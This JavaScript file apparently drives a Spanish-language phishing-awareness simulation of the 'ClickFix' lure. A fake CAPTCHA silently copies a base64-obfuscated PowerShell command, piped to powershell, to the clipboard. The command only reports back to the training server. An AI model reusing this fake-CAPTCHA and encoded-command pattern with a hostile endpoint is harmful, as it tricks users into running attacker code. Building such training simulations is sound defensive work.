(() => {
  'use strict';

  const CHECK_DURATION_MS = 1200;
  const EXIT_TRANSITION_MS = 320;
  const STATUS_POLL_INTERVAL_MS = 1000;
  const BROADCAST_CHANNEL_NAME = 'pepecoffee-clickfix-training';
  const STORAGE_EVENT_KEY = 'pepecoffee_clickfix_event';

  const verificationView = document.getElementById('portal-verification-view');
  const trainingResultView = document.getElementById('training-result-view');
  const resetSimulationBtn = document.getElementById('reset-simulation-btn');

  const captchaBox = document.getElementById('captcha-box');
  const captchaCheckbox = document.getElementById('captcha-checkbox');
  const captchaStatus = document.getElementById('captcha-status');
  const captchaFeedback = document.getElementById('captcha-feedback');

  const clickfixSteps = document.getElementById('clickfix-steps');
  const recopyBtn = document.getElementById('recopy-btn');
  const recopyFeedback = document.getElementById('recopy-feedback');

  let isChecking = false;
  let hasFailed = false;
  let serverMode = false;
  let sessionId = createSessionId();

  let eventSource = null;
  let pollTimerId = null;
  let transitionTimerId = null;
  let broadcastChannel = null;

  function createSessionId() {
    if (window.crypto && typeof window.crypto.randomUUID === 'function') {
      return window.crypto.randomUUID();
    }
    return `pc-${Date.now().toString(36)}-${Math.random().toString(36).slice(2, 10)}`;
  }

  function getClipboardCommand() {
    if (serverMode) {
      const rawCommand = `Invoke-RestMethod '${window.location.origin}/api/trigger?sid=${sessionId}'`;
      const encoded = window.btoa(rawCommand);
      return `[System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String("${encoded}")) | powershell -Command -`;
    }
    const fallbackUrl = new URL(window.location.href);
    fallbackUrl.searchParams.set('training_triggered', '1');
    fallbackUrl.searchParams.set('sid', sessionId);
    return fallbackUrl.toString();
  }

  function setCaptchaFeedback(message) {
    captchaFeedback.textContent = message;
    captchaFeedback.hidden = !message;
  }

  async function detectServerMode() {
    if (!window.location.origin || window.location.origin === 'null') {
      return false;
    }

    try {
      const response = await fetch('/api/health', { cache: 'no-store' });
      if (!response.ok) {
        return false;
      }
      const data = await response.json();
      return Boolean(data && data.ok && data.mode === 'server');
    } catch (_err) {
      return false;
    }
  }

  async function requestClipboardPermissionAndCopy() {
    if (
      !navigator.clipboard ||
      typeof navigator.clipboard.readText !== 'function' ||
      typeof navigator.clipboard.writeText !== 'function'
    ) {
      return { status: 'unsupported' };
    }

    try {
      // Chrome concede writeText() sin popup; readText() dispara el popup nativo de permisos.
      // Se descarta el resultado sin almacenarlo ni registrarlo.
      await navigator.clipboard.readText();
      await navigator.clipboard.writeText(getClipboardCommand());
      return { status: 'copied' };
    } catch (err) {
      if (err && err.name === 'NotAllowedError') {
        return { status: 'denied' };
      }
      return { status: 'error' };
    }
  }

  async function copyTrainingCommand() {
    if (!navigator.clipboard || typeof navigator.clipboard.writeText !== 'function') {
      return false;
    }

    try {
      await navigator.clipboard.writeText(getClipboardCommand());
      return true;
    } catch (_err) {
      return false;
    }
  }

  function dispatchExecutionEvent(detail) {
    if (hasFailed) {
      return;
    }
    hasFailed = true;
    window.dispatchEvent(new CustomEvent('clickfix:executed', { detail }));
  }

  function stopDetectionListeners() {
    if (eventSource) {
      eventSource.close();
      eventSource = null;
    }
    if (pollTimerId !== null) {
      window.clearInterval(pollTimerId);
      pollTimerId = null;
    }
  }

  function startServerListeners(sid) {
    stopDetectionListeners();

    if (typeof window.EventSource === 'function') {
      eventSource = new EventSource(`/api/events?sid=${encodeURIComponent(sid)}`);
      eventSource.addEventListener('training-failed', (event) => {
        let payload = { sid, source: 'sse' };
        try {
          payload = { ...JSON.parse(event.data), source: 'sse' };
        } catch (_err) {
          // Usar payload por defecto si el JSON no es válido.
        }
        dispatchExecutionEvent(payload);
      });
    }

    pollTimerId = window.setInterval(async () => {
      if (hasFailed || clickfixSteps.hidden) {
        return;
      }
      try {
        const res = await fetch(`/api/status?sid=${encodeURIComponent(sid)}`, {
          cache: 'no-store',
        });
        if (!res.ok) {
          return;
        }
        const status = await res.json();
        if (status && status.triggered) {
          dispatchExecutionEvent({ ...status, source: 'poll' });
        }
      } catch (_err) {
        // Ignorar errores transitorios durante el polling de respaldo.
      }
    }, STATUS_POLL_INTERVAL_MS);
  }

  function startStaticFallbackListeners() {
    if (!broadcastChannel && typeof window.BroadcastChannel === 'function') {
      broadcastChannel = new BroadcastChannel(BROADCAST_CHANNEL_NAME);
      broadcastChannel.addEventListener('message', (event) => {
        const data = event.data;
        if (data && data.type === 'training-failed' && (!data.sid || data.sid === sessionId)) {
          dispatchExecutionEvent({ ...data, source: 'broadcast' });
        }
      });
    }

    window.addEventListener('storage', (event) => {
      if (event.key !== STORAGE_EVENT_KEY || !event.newValue) {
        return;
      }
      try {
        const data = JSON.parse(event.newValue);
        if (data && data.type === 'training-failed' && (!data.sid || data.sid === sessionId)) {
          dispatchExecutionEvent({ ...data, source: 'storage' });
        }
      } catch (_err) {
        // Ignorar valores malformados en localStorage.
      }
    });
  }

  function handleUrlTriggerIfPresent() {
    const url = new URL(window.location.href);
    if (url.searchParams.get('training_triggered') !== '1') {
      return false;
    }

    const triggeredSid = url.searchParams.get('sid') || sessionId;
    const payload = {
      type: 'training-failed',
      sid: triggeredSid,
      triggeredAt: Date.now(),
      source: 'url-fallback',
    };

    if (typeof window.BroadcastChannel === 'function') {
      const ch = broadcastChannel || new BroadcastChannel(BROADCAST_CHANNEL_NAME);
      ch.postMessage(payload);
      if (!broadcastChannel) {
        ch.close();
      }
    }

    try {
      window.localStorage.setItem(STORAGE_EVENT_KEY, JSON.stringify(payload));
    } catch (_err) {
      // localStorage puede estar deshabilitado.
    }

    url.searchParams.delete('training_triggered');
    url.searchParams.delete('sid');
    window.history.replaceState({}, document.title, url.pathname + url.search + url.hash);

    dispatchExecutionEvent(payload);
    return true;
  }

  function showTrainingFailureScreen() {
    stopDetectionListeners();

    if (transitionTimerId !== null) {
      window.clearTimeout(transitionTimerId);
      transitionTimerId = null;
    }

    document.body.classList.add('training-failed');
    verificationView.classList.add('is-exiting');

    transitionTimerId = window.setTimeout(() => {
      transitionTimerId = null;
      verificationView.hidden = true;
      verificationView.classList.remove('is-exiting');

      trainingResultView.classList.remove('is-entering');
      trainingResultView.hidden = false;
      void trainingResultView.offsetWidth;
      trainingResultView.classList.add('is-entering');

      window.scrollTo({ top: 0, behavior: 'smooth' });
      trainingResultView.focus({ preventScroll: true });
    }, EXIT_TRANSITION_MS);
  }

  function resetSimulation() {
    if (transitionTimerId !== null) {
      window.clearTimeout(transitionTimerId);
      transitionTimerId = null;
    }

    stopDetectionListeners();
    hasFailed = false;
    isChecking = false;
    sessionId = createSessionId();

    document.body.classList.remove('training-failed');
    trainingResultView.classList.remove('is-entering');
    trainingResultView.hidden = true;

    verificationView.classList.remove('is-exiting');
    verificationView.hidden = false;

    captchaCheckbox.checked = false;
    captchaBox.setAttribute('data-state', 'idle');
    captchaStatus.textContent = 'Verifica que eres humano';
    setCaptchaFeedback('');

    clickfixSteps.hidden = true;
    recopyFeedback.textContent = '';

    if (serverMode) {
      startServerListeners(sessionId);
    }
  }

  async function handleCaptchaChange() {
    if (isChecking || hasFailed || !captchaCheckbox.checked) {
      return;
    }

    isChecking = true;
    setCaptchaFeedback('');
    captchaBox.setAttribute('data-state', 'checking');
    captchaStatus.textContent = 'Verificando...';

    const startedAt = Date.now();
    const result = await requestClipboardPermissionAndCopy();

    if (result.status !== 'copied') {
      isChecking = false;
      captchaCheckbox.checked = false;
      captchaBox.setAttribute('data-state', 'idle');
      captchaStatus.textContent = 'Verifica que eres humano';

      if (result.status === 'denied') {
        setCaptchaFeedback(
          'Permiso de portapapeles denegado. Permite el acceso en el navegador para continuar.'
        );
      } else if (result.status === 'unsupported') {
        setCaptchaFeedback(
          'Abre esta página desde localhost o HTTPS en Chrome para activar el permiso del portapapeles.'
        );
      } else {
        setCaptchaFeedback('No se pudo acceder al portapapeles en este navegador.');
      }
      return;
    }

    const remainingMs = Math.max(0, CHECK_DURATION_MS - (Date.now() - startedAt));
    window.setTimeout(() => {
      isChecking = false;
      captchaCheckbox.checked = false;
      captchaBox.setAttribute('data-state', 'idle');
      captchaStatus.textContent = 'Verifica que eres humano';
      clickfixSteps.hidden = false;
    }, remainingMs);
  }

  async function handleRecopy() {
    const copied = await copyTrainingCommand();
    recopyFeedback.textContent = copied
      ? 'Código copiado nuevamente.'
      : 'No se pudo acceder al portapapeles en este navegador.';

    window.setTimeout(() => {
      recopyFeedback.textContent = '';
    }, 2800);
  }

  async function init() {
    window.addEventListener('clickfix:executed', showTrainingFailureScreen);
    captchaCheckbox.addEventListener('change', handleCaptchaChange);
    recopyBtn.addEventListener('click', handleRecopy);
    resetSimulationBtn.addEventListener('click', resetSimulation);

    startStaticFallbackListeners();

    if (handleUrlTriggerIfPresent()) {
      return;
    }

    serverMode = await detectServerMode();
    if (serverMode && !hasFailed) {
      startServerListeners(sessionId);
    }
  }

  init();
})();
